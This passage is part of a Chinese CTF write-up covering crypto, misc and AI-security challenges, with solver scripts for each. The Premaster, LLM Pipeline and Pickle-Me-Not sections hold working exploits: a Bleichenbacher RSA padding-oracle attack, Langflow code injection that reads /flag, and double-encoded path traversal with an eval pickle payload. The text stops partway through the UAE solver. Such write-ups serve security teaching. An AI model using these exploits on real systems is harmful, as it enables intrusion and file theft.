取组合 `v = d·(A行) + 1·(B行) − Σ c_i·(I行)`（`c_i = ⌊(d·A_i+B_i)/n⌋`）：前 `t` 坐标 ≈ `n·k_i`，第 `t` 坐标 = **`d·K`**，第 `t+1` = `n·K`。`‖v‖≈nK√(t+2)` 而基向量 ≈`n²`，短 `n/(K√(t+2)) ≈ 2⁸/6.5 ≈ 40` 倍 → **LLL 直接捞出**，`d = v[t]/K`，再 `d·G == Q` 验证。

关键 PoC（`fpylll` + 手写 secp256k1 倍点，不依赖 Sage）：

```python
from fpylll import IntegerMatrix, LLL

def build(z, t, l):                      # l = nonce 前导零比特数
    K  = 1 << (256 - l)
    A  = [(R[i] * pow(S[i], -1, n)) % n for i in range(t)]
    Bc = [(z[i] * pow(S[i], -1, n)) % n for i in range(t)]
    M = IntegerMatrix(t + 2, t + 2)
    for i in range(t):
        M[i, i]     = n * n              # n²·I
        M[t, i]     = A[i] * n           # n·A
        M[t + 1, i] = Bc[i] * n          # n·B
    M[t, t], M[t + 1, t + 1] = K, n * K
    return M, K

def solve(z, t=40, l=8):
    M, K = build(z, t, l)
    LLL.reduction(M)
    for i in range(M.nrows):
        row = [int(M[i, j]) for j in range(M.ncols)]
        if row[t] % K:                   # 第 t 坐标必须是 d·K 的整倍
            continue
        for cand in (row[t] // K, -(row[t] // K)):
            d = cand % n
            if ec_mul(d) == (Qx, Qy):
                return d

# z_i = int(sha256(msg).digest()) % n；实测 l=8 第一发命中
d = 0x8fd7fa690b0b0cf8f897127c005d3def0ce98e8dca000ab00205cd156818f097
```

验证：`d·G == Q -> True`；回算 40 个 nonce 最高字节全 0、位长 241–248。
（偏置更小时同一格改用 `BKZ.Param(block_size=20..30)` 即可。）

#### 5. 解封 sealed

27 字节恰等于一个 `flag{...}` 的长度，且**没有额外 nonce/tag** → 确定性流，密钥由私钥派生：

```python
key  = hashlib.sha256(d.to_bytes(32, "big")).digest()
flag = bytes(a ^ b for a, b in zip(sealed, key))
# b'flag{top_byte_of_the_nonce}'
```

---

### 4. Premaster

#### 漏洞分析

服务端使用 2048 位 RSA 和 PKCS#1 v1.5 类型 2 填充。令模数长度为 `k` 字节，并定义：

```
B = 2^(8(k-2))
```

任何通过前两个字节检查的解密整数都满足：

```
2B <= m <= 3B-1
```

每次连接时，服务端发送当前会话的密文 `c` 和乘数 `s`。原始明文 `m` 以及 `(m*s) mod n` 都能通过完整填充检查。连接内还可以提交任意密文，并通过 `ok` 或 `bad` 获得填充预言机结果。由于每次重连都会重新生成随机填充，攻击全过程必须维持同一条 TLS 连接。

服务端检查了分隔零字节的位置，因此 `ok` 是区间条件的充分条件，`bad` 却不能直接排除整个数学区间。攻击只利用每个 `ok` 结果更新候选区间，仍然可以精确收敛。

#### 重盲化

利用服务端给出的合规乘数构造：

```
c' = c * s^e mod n
m' = m * s mod n
```

`m'` 已知能通过填充检查，可以把 `c'` 当作一份新的合规初始密文执行标准 Bleichenbacher 攻击。恢复 `m'` 后计算：

```
m = m' * s^(-1) mod n
```

这样避免直接使用泄露乘数更新原始区间后，下一次合规乘数可能距离很远的问题。

对当前候选区间 `[a,b]` 和合规乘数 `s_i`，枚举所有可能的整数 `r`：

```
ceil((a*s_i-(3B-1))/n) <= r <= floor((b*s_i-2B)/n)
```

并与下列新区间求交：

```
[ceil((2B+r*n)/s_i), floor((3B-1+r*n)/s_i)]
```

当只剩一个区间时，使用 Bleichenbacher 的单区间搜索公式生成候选乘数。为了降低网络往返开销，Exp 每次流水发送 128 个密文并按顺序接收结果。

#### Exp

```python
#!/usr/bin/env python3

import math
import re
import socket
import ssl
import sys

N = 26053711197494345044781792077684912715021496527090136170200684647867265472090211834710019839499107995669155152828437896116662002233291085930822051870305763730149854492858590504378536095737328118664985736152084079800882198391309368647378331467360788476262812209190311267210497136432749618866195431576788245257578944400642543842611237033327500755489384635255355477488050218362690346216157317101091056613531444602254303947713075065315141018050424970114665608081069231050100673543130979972703432232664846464287183328555447235439966638024174265363366180280032770503317829739744455034691040984563526167517235779809547052041
E = 65537
BATCH = 128

def ceil_div(a, b):
    return -(-a // b)

class Oracle:
    def __init__(self, host, port):
        raw = socket.create_connection((host, port), timeout=30)
        raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.sock = ctx.wrap_socket(raw, server_hostname=host)
        self.sock.settimeout(30)
        self.io = self.sock.makefile("rwb", buffering=0)
        banner = self.io.readline(8192).strip()
        match = re.fullmatch(rb"session ([0-9a-fA-F]+) ([0-9]+)", banner)
        if match is None:
            raise RuntimeError(f"bad banner: {banner!r}")
        c = int(match.group(1), 16)
        self.factor = int(match.group(2))
        if math.gcd(self.factor, N) != 1:
            raise RuntimeError("noninvertible multiplier")

        # Work on c' = c * factor^e. Its plaintext is known to be conforming.
        self.c = c * pow(self.factor, E, N) % N
        self.cache = {1: True}
        self.queries = 0

    def query_many(self, values):
        values = list(values)
        missing = list(dict.fromkeys(s for s in values if s not in self.cache))
        for offset in range(0, len(missing), BATCH):
            chunk = missing[offset : offset + BATCH]
            payload = bytearray()
            for s in chunk:
                test_c = self.c * pow(s, E, N) % N
                payload.extend(f"{test_c:x}\n".encode())
            self.io.write(payload)
            for s in chunk:
                reply = self.io.readline(8192).strip()
                if reply not in (b"ok", b"bad"):
                    raise RuntimeError(f"oracle disconnected: {reply!r}")
                self.cache[s] = reply == b"ok"
                self.queries += 1
        return [self.cache[s] for s in values]

    def close(self):
        self.io.close()
        self.sock.close()

def merge(intervals):
    intervals.sort()
    result = []
    for low, high in intervals:
        if result and low <= result[-1][1] + 1:
            result[-1] = (result[-1][0], max(result[-1][1], high))
        else:
            result.append((low, high))
    return result

def narrow(intervals, s, B):
    result = []
    for a, b in intervals:
        r_min = ceil_div(a * s - (3 * B - 1), N)
        r_max = (b * s - 2 * B) // N
        for r in range(r_min, r_max + 1):
            low = max(a, ceil_div(2 * B + r * N, s))
            high = min(b, (3 * B - 1 + r * N) // s)
            if low <= high:
                result.append((low, high))
    result = merge(result)
    if not result:
        raise RuntimeError("empty interval set")
    return result

def find_initial(oracle, start):
    s = start
    while True:
        values = list(range(s, s + BATCH))
        replies = oracle.query_many(values)
        for candidate, ok in zip(values, replies):
            if ok:
                return candidate
        s += BATCH

def find_next(oracle, a, b, previous_s, B):
    r = ceil_div(2 * (b * previous_s - 2 * B), N)
    pending = []
    while True:
        low = max(previous_s + 1, ceil_div(2 * B + r * N, b))
        high = (3 * B - 1 + r * N) // a
        for s in range(low, high + 1):
            pending.append(s)
            if len(pending) == BATCH:
                replies = oracle.query_many(pending)
                for candidate, ok in zip(pending, replies):
                    if ok:
                        return candidate
                pending.clear()
        r += 1

def recover(oracle):
    k = (N.bit_length() + 7) // 8
    B = 1 << (8 * (k - 2))
    intervals = [(2 * B, 3 * B - 1)]
    s = find_initial(oracle, ceil_div(N, 3 * B))
    intervals = narrow(intervals, s, B)
    rounds = 1

    while len(intervals) != 1 or intervals[0][0] != intervals[0][1]:
        if len(intervals) > 1:
            s = find_initial(oracle, s + 1)
        else:
            s = find_next(oracle, *intervals[0], s, B)
        intervals = narrow(intervals, s, B)
        rounds += 1
        if rounds % 25 == 0:
            width = sum(b - a + 1 for a, b in intervals)
            print(
                f"round={rounds} queries={oracle.queries} "
                f"intervals={len(intervals)} width_bits={width.bit_length()}",
                file=sys.stderr,
                flush=True,
            )

    print(f"converged: rounds={rounds} queries={oracle.queries}", file=sys.stderr)
    m_blinded = intervals[0][0]
    return m_blinded * pow(oracle.factor, -1, N) % N

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "qi23rcte.nestctf.cyberpeace.cn"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 58999
    oracle = Oracle(host, port)
    try:
        m = recover(oracle)
    finally:
        oracle.close()

    k = (N.bit_length() + 7) // 8
    encoded = m.to_bytes(k, "big")
    if encoded[:2] != b"\x00\x02":
        raise RuntimeError("invalid recovered block")
    separator = encoded.find(b"\x00", 2)
    if separator < 10:
        raise RuntimeError("invalid padding")
    print(encoded[separator + 1 :].decode("ascii"))

if __name__ == "__main__":
    main()
```

本次会话在 2017 轮、288083 次预言机查询后收敛。恢复出的 256 字节编码块以 `00 02` 开头，分隔零字节位于下标 209，填充长度为 207 字节，结构检查全部通过。

```
flag{gt542M2Ka71JlaJZ7vveOuAUb5fgu1Uug4Mu6mem}
```

---

### 5. dropout

题目给出模数 `q = 7681`、维度 `n = 32`、样本数 `m = 64`，以及矩阵 `A` 和向量 `b`。它们满足

```
b = A s + e (mod q)
```

其中秘密 `s` 是二进制向量，误差 `e` 的每个分量都在 `{-1, 0, 1}` 中。还给出一个 28 字节的 `masked_update`。

#### 恢复秘密

构造下面的行格基：

```
[ I_n   A^T    0 ]
[  0    qI_m   0 ]
[  0     b^T   1 ]
```

若 `b = As + e + qk`，用最后一行减去由 `s` 指定的前 `n` 行，再适当加上 `qI_m` 的行，可以得到

```
(-s, -e, 1)
```

`s` 和 `e` 都很小，所以该向量远短于格中的普通向量。对格基执行 LLL 后，最短行的平方范数只有 `55`，而随后各行的平方范数约为数百万。由其首段读出秘密：

```
10000001000001100011101001110100
```

将秘密代回全部 64 个样本，所得中心化残差的最大绝对值为 `1`，验证了恢复结果。

#### 解开掩码

掩码是 `SHA-256(bytes(s))`。将 `masked_update` 与摘要的前 28 字节逐字节异或即可得到明文。

完整 Exp：

```python
#!/usr/bin/env python3
import hashlib
import json
import sys
from pathlib import Path

from flint import fmpz_mat

def centered(value: int, modulus: int) -> int:
    value %= modulus
    return value - modulus if value > modulus // 2 else value

def recover_secret(data: dict) -> tuple[list[int], list[int]]:
    q = data["q"]
    n = data["n"]
    m = data["m"]
    matrix = data["A"]
    vector = data["b"]
    dimension = n + m + 1

    basis = []
    for column in range(n):
        row = [0] * dimension
        row[column] = 1
        for sample in range(m):
            row[n + sample] = matrix[sample][column]
        basis.append(row)

    for sample in range(m):
        row = [0] * dimension
        row[n + sample] = q
        basis.append(row)

    basis.append([0] * n + vector + [1])
    reduced = fmpz_mat(basis).lll(delta=0.99, eta=0.51)
    rows = [
        [int(reduced[i, j]) for j in range(dimension)]
        for i in range(dimension)
    ]
    rows.sort(key=lambda row: sum(value * value for value in row))

    for row in rows:
        if abs(row[-1]) != 1:
            continue
        secret = [-row[-1] * value for value in row[:n]]
        errors = [
            centered(
                sum(matrix[i][j] * secret[j] for j in range(n)) - vector[i],
                q,
            )
            for i in range(m)
        ]
        if all(bit in (0, 1) for bit in secret) and max(map(abs, errors)) <= 1:
            return secret, errors

    raise RuntimeError("LLL reduction did not expose the embedded LWE vector")

def main() -> None:
    source = Path(sys.argv[1] if len(sys.argv) > 1 else "samples.json")
    data = json.loads(source.read_text(encoding="utf-8"))
    secret, errors = recover_secret(data)

    ciphertext = bytes.fromhex(data["masked_update"])
    mask = hashlib.sha256(bytes(secret)).digest()
    plaintext = bytes(left ^ right for left, right in zip(ciphertext, mask))

    print("secret:", "".join(map(str, secret)))
    print("max |error|:", max(map(abs, errors)))
    print(plaintext.decode())

if __name__ == "__main__":
    main()
```

Flag：`flag{mask_seed_from_dropout}`

---

## Misc

### 6. LLM Pipeline

#### 分析

入口是开启自动登录的 Langflow。请求 `/api/v1/auto_login` 可以取得普通用户访问令牌。`/api/v1/validate/code` 已经只做静态编译，函数默认参数和装饰器不会执行，因此转向前端实际使用的 `/api/v1/custom_component`。

自定义组件接口会解析并执行组件类，以生成模板和元数据。服务增加的 AST 沙箱会拒绝 `os`、`pathlib`、`base64` 等显式导入，但没有限制 `open`、`__import__` 等内置函数。类属性在模板构建阶段立即求值，`description` 又会出现在 JSON 响应的 `data.description` 字段中。把 `open("/flag").read()` 放入 `description`，即可在组件校验响应中获得 flag。

#### Exp

```python
#!/usr/bin/env python3
import json
import sys
import urllib.error
import urllib.request

def request_json(url, *, method="GET", token=None, data=None):
    body = None if data is None else json.dumps(data).encode()
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    request = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(request, timeout=30) as response:
            return json.load(response)
    except urllib.error.HTTPError as error:
        detail = error.read().decode(errors="replace")
        raise RuntimeError(f"HTTP {error.code}: {detail}") from error

def exploit(base_url):
    base_url = base_url.rstrip("/")
    auth = request_json(f"{base_url}/api/v1/auto_login")

    component = '''from langflow.custom import Component
from langflow.io import Output

class FlagReader(Component):
    display_name = "Flag Reader"
    description = str(open("/flag").read())
    icon = "braces"
    name = "FlagReader"
    outputs = [Output(display_name="Result", name="result", method="build")]

    def build(self) -> str:
        return "ok"
'''

    response = request_json(
        f"{base_url}/api/v1/custom_component",
        method="POST",
        token=auth["access_token"],
        data={"code": component, "frontend_node": None},
    )
    return response["data"]["description"].strip()

if __name__ == "__main__":
    if len(sys.argv) != 2:
        raise SystemExit(f"usage: {sys.argv[0]} http://host:port")
    print(exploit(sys.argv[1]))
```

运行：

```
python exp.py http://dhbkc5jw.nestctf.cyberpeace.cn:58080
```

Flag：

```
flag{2db2s9HLHq7oV7sJVrWA94KT8uDm7hyrGpQXnDkt}
```

---

### 7. Pickle-Me-Not

#### 入口分析

站点前端公开了以下信息：

- 模型名为 `fleet-aux-v3`，版本为 17；
- 导入任务为 `IMP-2026-0917-017`；
- 隔离原因为 Pickle 中出现 `modelhub_compat.rebuild_legacy_token`；
- 工件预览链先后执行两次 `url-unquote`，访问策略位于两次解码之间；
- 公共命名空间为 `repository:/public/`，仓库边界为 `repository:/`。

将 `../quarantine/import_ticket.json` 中的路径分隔符和两个点双重编码，得到：

```
%252e%252e%252fquarantine%252fimport_ticket.json
```

第一次解码后，策略看到的路径中仍保留编码字符，因此通过公共命名空间检查。存储适配器第二次解码后产生真实的目录穿越，最终读取隔离区的票据。票据给出了重放令牌以及需要检查的证据文件。

#### 隔离取证

兼容重放接口接受带有 `LEGACY\n` 前缀的 Pickle，并要求提交对应隔离票据。构造自己的 Pickle，让它在隔离工作器中读取指定证据文件并返回 Base64。该过程只反序列化自行生成的载荷，本地没有加载未知检查点。

取得 `repository_manifest.json` 后，先校验隔离检查点和 Safetensors 分片的 SHA-256。`quarantine_snapshot.pt` 是 PyTorch ZIP，直接用 `zipfile` 读取成员，不进行解压和反序列化。`data.pkl` 使用 `pickletools.genops` 完整反汇编，发现异常调用：

```
modelhub_compat.rebuild_legacy_token(
    tensor_view,
    "legacy-tar-bridge/quarantine-17",
    "6c6f61645f736166655f323032365f31",
    89,
    1584683888,
)
```

传入函数的张量视图来自字节存储 `2`，参数为：

```
storage_offset = 19
shape = (4, 32)
stride = (67, 2)
```

因此密文按下面的下标顺序取得：

```python
storage[19 + row * 67 + column * 2]
```

Safetensors 索引指出 `guard.kdf_salt` 位于第一个分片。按照 Safetensors 格式读取 8 字节小端头长度、JSON 头和数据区，得到 16 字节盐：

```
69c429c475ee3c2c89aa14ae514d2c75
```

导入诊断给出的密钥流分组公式为：

```
sha256(utf8(global|route_id|nonce|storage_key|peer_salt_hex) || counter_be32)
```

计数器从 0 开始，逐块拼接 SHA-256 输出，再与张量视图的前 89 字节异或。最后一个参数 `1584683888` 是预期 CRC-32，即 `0x5e745b70`。解密结果的 CRC-32 完全一致：

```
MODEL_IMPORT_REVIEW|tensor=guard.trace|flag{9rbxHIwLGWgFm5iwRfQyl94hWqsah9aWl1ypyfSc}|END
```

#### Exp

```python
#!/usr/bin/env python3
"""Pickle-Me-Not exploit and static evidence decoder (standard library only)."""

from __future__ import annotations

import argparse
import ast
import base64
import hashlib
import io
import json
import pickle
import pickletools
import re
import struct
import urllib.error
import urllib.request
import zipfile
import zlib

JOB_ID = "IMP-2026-0917-017"
QUARANTINE_ROOT = "/app/repository/quarantine"

def request_json(url: str, body: dict[str, str] | None = None) -> dict:
    data = None
    headers: dict[str, str] = {}
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    request = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            return json.load(response)
    except urllib.error.HTTPError as error:
        detail = error.read().decode("utf-8", "replace")
        raise RuntimeError(f"HTTP {error.code}: {detail}") from error

def read_quarantine_json(base_url: str, name: str) -> dict:
    if not name.endswith(".json") or "/" in name or "\\" in name:
        raise ValueError("invalid evidence name")
    confused_path = "%252e%252e%252fquarantine%252f" + name
    url = f"{base_url}/api/v1/artifacts?path={confused_path}"
    return request_json(url)

class EvalPayload:
    def __init__(self, expression: str):
        self.expression = expression

    def __reduce__(self):
        return eval, (self.expression,)

def replay_expression(base_url: str, ticket: str, expression: str):
    payload = b"LEGACY\n" + pickle.dumps(EvalPayload(expression), protocol=4)
    response = request_json(
        f"{base_url}/api/v1/import-jobs/{JOB_ID}/replay",
        {
            "ticket": ticket,
            "pickle_b64": base64.b64encode(payload).decode("ascii"),
        },
    )
    return ast.literal_eval(response["result"])

def read_evidence(base_url: str, ticket: str, name: str) -> bytes:
    allowed = {
        "model-00001-of-00002.safetensors",
        "quarantine_snapshot.pt",
    }
    if name not in allowed:
        raise ValueError("evidence name is not allowlisted")
    remote_path = f"{QUARANTINE_ROOT}/{name}"
    expression = (
        "__import__('base64').b64encode("
        f"open('{remote_path}','rb').read()).decode('ascii')"
    )
    return base64.b64decode(replay_expression(base_url, ticket, expression), validate=True)

def verify_hash(blob: bytes, expected: str, label: str) -> None:
    actual = hashlib.sha256(blob).hexdigest()
    if actual != expected:
        raise ValueError(f"SHA-256 mismatch for {label}: {actual}")

def read_guard_salt(shard: bytes) -> bytes:
    if len(shard) < 8:
        raise ValueError("truncated Safetensors shard")
    header_size = struct.unpack("<Q", shard[:8])[0]
    header_end = 8 + header_size
    if header_end > len(shard):
        raise ValueError("invalid Safetensors header size")
    header = json.loads(shard[8:header_end].decode("utf-8"))
    tensor = header["guard.kdf_salt"]
    if tensor["dtype"] != "U8" or tensor["shape"] != [16]:
        raise ValueError("unexpected guard.kdf_salt layout")
    start, end = tensor["data_offsets"]
    return shard[header_end + start : header_end + end]

def parse_snapshot(snapshot: bytes) -> tuple[bytes, str, str, str, int, int]:
    with zipfile.ZipFile(io.BytesIO(snapshot)) as archive:
        pickle_data = archive.read("quarantine_snapshot/data.pkl")
        storage = archive.read("quarantine_snapshot/data/2")

    operations = list(pickletools.genops(pickle_data))
    global_reference = next(
        argument
        for opcode, argument, _ in operations
        if opcode.name == "GLOBAL"
        and argument == "modelhub_compat rebuild_legacy_token"
    )
    strings = [
        argument
        for opcode, argument, _ in operations
        if opcode.name == "BINUNICODE"
    ]
    route_id = next(value for value in strings if value.startswith("legacy-tar-bridge/"))
    nonce = next(value for value in strings if re.fullmatch(r"[0-9a-f]{32}", value))
    expected_crc32 = next(
        argument for opcode, argument, _ in operations if opcode.name == "LONG1"
    )

    ciphertext = bytes(
        storage[19 + row * 67 + column * 2]
        for row in range(4)
        for column in range(32)
    )
    plaintext_length = 89
    qualified_global = global_reference.replace(" ", ".")
    return ciphertext, qualified_global, route_id, nonce, plaintext_length, expected_crc32

def kdf(material: bytes, length: int) -> bytes:
    output = bytearray()
    counter = 0
    while len(output) < length:
        output.extend(hashlib.sha256(material + counter.to_bytes(4, "big")).digest())
        counter += 1
    return bytes(output[:length])

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "base_url",
        nargs="?",
        default="http://r5nqxe4r.nestctf.cyberpeace.cn:58080",
    )
    args = parser.parse_args()
    base_url = args.base_url.rstrip("/")

    job = request_json(f"{base_url}/api/v1/import-jobs/{JOB_ID}")["job"]
    if job["status"] != "Quarantined":
        raise ValueError("unexpected import job state")

    ticket_record = read_quarantine_json(base_url, "import_ticket.json")
    manifest = read_quarantine_json(base_url, "repository_manifest.json")
    ticket = ticket_record["ticket"]

    snapshot = read_evidence(base_url, ticket, "quarantine_snapshot.pt")
    shard = read_evidence(base_url, ticket, "model-00001-of-00002.safetensors")
    snapshot_hash = next(
        item["sha256"]
        for item in manifest["models"]
        if item["name"] == "quarantine_snapshot.pt"
    )
    shard_hash = next(
        item["sha256"]
        for item in manifest["safe_peer"]["shards"]
        if item["name"] == "model-00001-of-00002.safetensors"
    )
    verify_hash(snapshot, snapshot_hash, "quarantine_snapshot.pt")
    verify_hash(shard, shard_hash, "model-00001-of-00002.safetensors")

    ciphertext, global_name, route_id, nonce, length, expected_crc32 = parse_snapshot(snapshot)
    peer_salt = read_guard_salt(shard)
    storage_key = "2"
    material = (
        f"{global_name}|{route_id}|{nonce}|{storage_key}|{peer_salt.hex()}"
    ).encode("utf-8")
    stream = kdf(material, length)
    plaintext = bytes(a ^ b for a, b in zip(ciphertext[:length], stream))
    actual_crc32 = zlib.crc32(plaintext) & 0xFFFFFFFF
    if actual_crc32 != expected_crc32:
        raise ValueError(
            f"CRC-32 mismatch: 0x{actual_crc32:08x} != 0x{expected_crc32:08x}"
        )

    message = plaintext.decode("utf-8")
    flag = re.search(r"flag\{[^}]+\}", message)
    if flag is None:
        raise ValueError(f"flag not found in decoded record: {message!r}")
    print(flag.group(0))

if __name__ == "__main__":
    main()
```

#### Flag

```
flag{9rbxHIwLGWgFm5iwRfQyl94hWqsah9aWl1ypyfSc}
```

---

### 8. Causal Mosaic

#### 题目分析

题目给出 9 个事件和三份局部日志，共计 10 条先后约束。需要把三种编码统一转换为有向边：

- A 中的 `before` 与 `after` 直接表示 `before -> after`。
- B 的 `X <- Y` 表示右侧事件先发生，因此转换为 `Y -> X`。
- C 的 `[i, j]` 表示原始 `events` 数组中的第 `i` 个事件先于第 `j` 个事件。索引从 0 开始，解释前不能重排事件数组。

`local_tick` 是各日志自己的展示值，不能跨日志比较。事件权重只用于验证器生成规范输出，也不影响拓扑序。

把所有边合并后，使用 Kahn 算法维护每个事件的入度。每次取出一个入度为 0 的事件加入答案，删除它的所有出边；新出现的零入度事件继续入队。输出 9 个事件后，再逐边检查起点在终点之前，最后把同一个数组提交给 A、B、C。

本次实例合并得到：

```
event-eafe83 -> event-559156
event-968fd0 -> event-b7e95a
event-1d9941 -> event-824a10
event-e4393b -> event-812a8a
event-eafe83 -> event-968fd0
event-ccd38e -> event-1d9941
event-1d9941 -> event-e4393b
event-b7e95a -> event-1d9941
event-559156 -> event-ccd38e
event-824a10 -> event-812a8a
```

得到一个合法拓扑序：

```
event-eafe83, event-968fd0, event-b7e95a, event-559156, event-ccd38e, event-1d9941, event-824a10, event-e4393b, event-812a8a
```

三个验证器均返回 `valid = true`，规范值为 `207`，摘要为 `38b4e640a8e2264b6aa5c1cc6d00fcec9782abb8044bb4ddbc3b0ba0d4f5cb0f`。

#### Exp

```python
#!/usr/bin/env python3
import argparse
import heapq
import json
from urllib.request import ProxyHandler, Request, build_opener

def post(base, path, body):
    request = Request(
        base.rstrip("/") + path,
        data=json.dumps(body).encode("utf-8"),
        headers={"Content-Type": "application/json"},
    )
    with build_opener(ProxyHandler({})).open(request, timeout=30) as response:
        return json.load(response)

def solve(challenge):
    events = challenge["events"]
    ids = [event["id"] for event in events]
    traces = challenge["traces"]
    edges = []

    for row in traces["A"]:
        edges.append((row["before"], row["after"]))

    for row in traces["B"]:
        after, before = map(str.strip, row["relation"].split("<-"))
        edges.append((before, after))

    for row in traces["C"]:
        before_index, after_index = row["pair"]
        edges.append((ids[before_index], ids[after_index]))

    rank = {event_id: index for index, event_id in enumerate(ids)}
    successors = {event_id: set() for event_id in ids}
    indegree = {event_id: 0 for event_id in ids}
    for before, after in edges:
        if after not in successors[before]:
            successors[before].add(after)
            indegree[after] += 1

    ready = [(rank[event_id], event_id) for event_id in ids if indegree[event_id] == 0]
    heapq.heapify(ready)
    order = []
    while ready:
        _, current = heapq.heappop(ready)
        order.append(current)
        for following in sorted(successors[current], key=rank.__getitem__):
            indegree[following] -= 1
            if indegree[following] == 0:
                heapq.heappush(ready, (rank[following], following))

    assert len(order) == len(ids) == 9
    assert set(order) == set(ids)
    position = {event_id: index for index, event_id in enumerate(order)}
    assert all(position[before] < position[after] for before, after in edges)
    return order

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--base", required=True)
    args = parser.parse_args()

    instance = post(args.base, "/api/new", {})
    order = solve(instance["challenge"])
    answer = {executor: order for executor in ("A", "B", "C")}
    result = post(
        args.base,
        "/api/submit",
        {
            "session_id": instance["session_id"],
            "question_id": instance["question_id"],
            "inputs": answer,
        },
    )
    print(json.dumps(result, ensure_ascii=False, indent=2))
    if not result.get("complete") or "flag" not in result:
        raise SystemExit("submission failed")
    print(result["flag"])

if __name__ == "__main__":
    main()
```

#### Flag

```
flag{W3nxZB8RVy4tcddDVAvpHIo8}
```

---

### 9. SilentWeights

#### 分析

`model.pt` 使用 PyTorch 的 ZIP 序列化格式。静态查看 `data.pkl` 可以得到六个连续存储区与参数的对应关系：

| 存储区 | 参数 | 形状 |
| --- | --- | --- |
| `data/0` | `fc1.weight` | `64 × 16` |
| `data/1` | `fc1.bias` | `64` |
| `data/2` | `fc2.weight` | `32 × 64` |
| `data/3` | `fc2.bias` | `32` |
| `data/4` | `fc3.weight` | `10 × 32` |
| `data/5` | `fc3.bias` | `10` |

这些参数都是小端序 float32。将 float32 的原始 32 位表示当作无符号整数，按 `fc2.weight` 的原顺序取每个整数的最低有效位，再按高位优先把每 8 位组成一个字节，得到的字节流开头为：

```
00 27 66 6c 61 67 7b 77 33 31 67 68 74 73 5f 64 ...
```

前两个字节 `00 27` 是大端 16 位长度头，数值为 39；后面紧跟 39 字节 ASCII 载荷。修改最低有效位只会让单精度权重产生一个 ULP 以内的变化，所以模型精度与常规权重分布都不会出现明显异常。

#### Exp

```python
#!/usr/bin/env python3
import argparse
import struct
import zipfile
from pathlib import Path

def pack_msb_first(bits: list[int]) -> bytes:
    output = bytearray()
    for offset in range(0, len(bits) - 7, 8):
        value = 0
        for bit in bits[offset : offset + 8]:
            value = (value << 1) | bit
        output.append(value)
    return bytes(output)

def extract_flag(model_path: Path) -> str:
    with zipfile.ZipFile(model_path) as archive:
        candidates = [
            name for name in archive.namelist() if name.endswith("/data/2")
        ]
        if len(candidates) != 1:
            raise RuntimeError("cannot uniquely locate fc2.weight storage")
        raw = archive.read(candidates[0])

    if len(raw) % 4:
        raise RuntimeError("fc2.weight storage is not aligned to float32")

    bits = [value & 1 for (value,) in struct.iter_unpack("<I", raw)]
    hidden = pack_msb_first(bits)
    if len(hidden) < 2:
        raise RuntimeError("LSB stream has no length header")
    length = int.from_bytes(hidden[:2], "big")
    payload = hidden[2 : 2 + length]
    if len(payload) != length:
        raise RuntimeError("payload length exceeds the LSB stream")
    return payload.decode("ascii")

def main() -> None:
    parser = argparse.ArgumentParser(
        description="Extract the bit-0 payload from SilentWeights model.pt"
    )
    parser.add_argument("model", type=Path, help="path to model.pt")
    args = parser.parse_args()
    print(extract_flag(args.model))

if __name__ == "__main__":
    main()
```

运行方式：

```bash
python solve.py model.pt
```

输出：

```
flag{w31ghts_d0nt_l13_but_th3y_wh1sp3r}
```

#### Flag

```
flag{w31ghts_d0nt_l13_but_th3y_wh1sp3r}
```

---

### 10. UAE

#### 分析

`config.json` 给出了完整的生成参数。样本由 `google/ddpm-cifar10-32`、1000 步确定性 Guided DDIM 和目标分类器共同生成，二维码载荷被叠加到初始噪声中：

[
x_T = G + P
]

其中 `G` 是种子 555 生成的高斯噪声，`P` 是经过种子 20261012 的逐像素正负一掩码调制后的二维码。二维码为 25×25，每个模块依次放入三个通道的 2×2 块中。

先将 `x_adv.npy` 输入附带的分类器，最大概率类别为 3，即 cat，因此分类器引导的目标类别是 3。`sampler.py` 中的生成过程是确定性的，可以逐步求解生成公式：

[
x_{t-1}=A x_t+B\hat\epsilon(x_t,t)
]

固定当前的噪声预测后可得：

[
x_t=\frac{x_{t-1}-B\hat\epsilon(x_t,t)}{A}
]

从 `x_adv` 沿 1000 个时间步正向执行一次定点更新，即可得到精度足够的初始噪声。随后重新生成 `G`，计算 `(x_T-G)×mask`，对每个 2×2 块取平均值。负值对应深色模块，正值对应浅色模块。拼接前 625 个模块并加入静区后，二维码内容为：

```
dr34m_0f_n01s3
```

#### Exp

```python
import argparse
import os
from pathlib import Path

import cv2
import numpy as np
import torch
import torch.nn as nn
from diffusers import DDPMPipeline
from torchvision.models import resnet18

class CifarResNet18(nn.Module):
    def __init__(self):
        super().__init__()
        net = resnet18(weights=None, num_classes=10)
        net.conv1 = nn.Conv2d(
            3, 64, kernel_size=3, stride=1, padding=1, bias=False
        )
        net.maxpool = nn.Identity()
        self.net = net
        self.register_buffer(
            "mean", torch.tensor([0.4914, 0.4822, 0.4465]).view(1, 3, 1, 1)
        )
        self.register_buffer(
            "std", torch.tensor([0.2470, 0.2435, 0.2616]).view(1, 3, 1, 1)
        )

    def forward(self, x):
        x = ((x + 1.0) / 2.0 - self.mean) / self.std
        return self.net(x)

class GuidedDDIM:
    def __init__(self, unet, scheduler, steps=1000):
        self.unet = unet
        self.ab = scheduler.alphas_cumprod.to(dtype=torch.float32)
        self.ts = np.round(np.arange(steps) * (1000 / steps)).astype(int)

    def eps(self, x, timestep, guidance):
        alpha_bar = self.ab[timestep]
        with torch.enable_grad():
            x_grad = x.detach().requires_grad_(True)
            epsilon = self.unet(x_grad, timestep).sample
            x0 = (
                x_grad - (1.0 - alpha_bar).sqrt() * epsilon
            ) / alpha_bar.sqrt()
            logits = guidance["classifier"](x0.clamp(-1.0, 1.0))
            log_probability = torch.log_softmax(logits, dim=-1)
            gradient = torch.autograd.grad(
                log_probability[:, guidance["target"]].sum(), x_grad
            )[0]
        return (
            epsilon
            - guidance["scale"] * (1.0 - alpha_bar).sqrt() * gradient
        ).detach()

    def invert_fixedpoint(self, image, guidance, iterations=1):
        x = image
